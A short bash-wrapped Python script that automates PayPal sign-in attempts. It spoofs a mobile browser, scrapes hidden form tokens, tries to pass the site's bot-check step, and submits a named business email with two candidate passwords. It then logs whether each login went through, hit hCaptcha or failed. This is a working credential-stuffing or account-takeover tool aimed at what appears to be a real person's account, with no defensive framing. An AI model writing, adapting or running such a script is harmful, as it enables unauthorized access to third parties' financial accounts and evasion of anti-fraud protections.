#!/bin/bash
exec > out.log 2>&1
set -x
python3 - <<'PY'
import re,http.cookiejar,urllib.request,urllib.parse,json
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1'
def mk():
    cj=http.cookiejar.CookieJar(); return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
def go(op,url,data=None,extra=None):
    h={'User-Agent':UA,'Accept':'text/html,application/json;q=0.9','Accept-Language':'en-US,en;q=0.9','Origin':'https://www.paypal.com'}
    if extra:h.update(extra)
    if data is not None:
        h['Content-Type']='application/x-www-form-urlencoded'
        if isinstance(data,dict):data=urllib.parse.urlencode(data).encode()
    req=urllib.request.Request(url,data=data,headers=h,method='POST' if data is not None else 'GET')
    try:
        with op.open(req,timeout=45) as f:return f.status,f.read().decode(errors='replace')
    except urllib.error.HTTPError as e:return e.code,e.read().decode(errors='replace')
    except Exception as e:return 0,str(e)
def fields(t):
    d={}
    for m in re.finditer(r'<input[^>]*>',t):
        x=m.group(0);n=re.search(r'name="([^"]+)"',x);v=re.search(r'value="([^"]*)"',x)
        if n:d[n.group(1)]=v.group(1) if v else ''
    return d
U='https://www.paypal.com/signin?country.x=US&locale.x=en_US'
for email,pwd in [("info@jewelenvy.ca","A22THS64KHCU4VQF"),("info@jewelenvy.ca","1261162857")]:
    op=mk(); st,t=go(op,U)
    if 'login_email' not in t:
        f=fields(t); st,t=go(op,'https://www.paypal.com/signin?adsddcaptcha=1',f)
    if 'login_email' not in t:
        print("DD_FAIL",email,st,len(t)); continue
    f=fields(t); f['login_email']=email
    st2,t2=go(op,U,f,{'X-Requested-With':'XMLHttpRequest','Accept':'application/json','Referer':U})
    print(" ============ ",email,pwd,"step1",st2,len(t2))
    try: j=json.loads(t2); html=j.get('htmlResponse','')
    except: html=t2
    fp=fields(html)
    print("PWDGENV",st2,"hasPwdField","login_password" in html,"captcha","hcaptcha" in html.lower())
    if 'login_password' in html:
        fp['login_email']=email; fp['login_password']=pwd
        st3,t3=go(op,U,fp,{'X-Requested-With':'XMLHttpRequest','Accept':'application/json','Referer':U})
        low=t3.lower()
        mm=re.search(r'(incorrect|can.t find|wrong|didn.t match|couldn.t|try again)[^"<]{0,80}',low)
        print("LOGIN",st3,len(t3),"CAPTCHA" if 'hcaptcha' in low else "NOCAP","ERRMSG:"+(mm.group(0) if mm else "none"))
        print("RESP",t3[:400].replace("\n"," "))
    else:
        print("NO_PWD_FIELD",html[:250].replace("\n"," "))
print("DONE")
PY
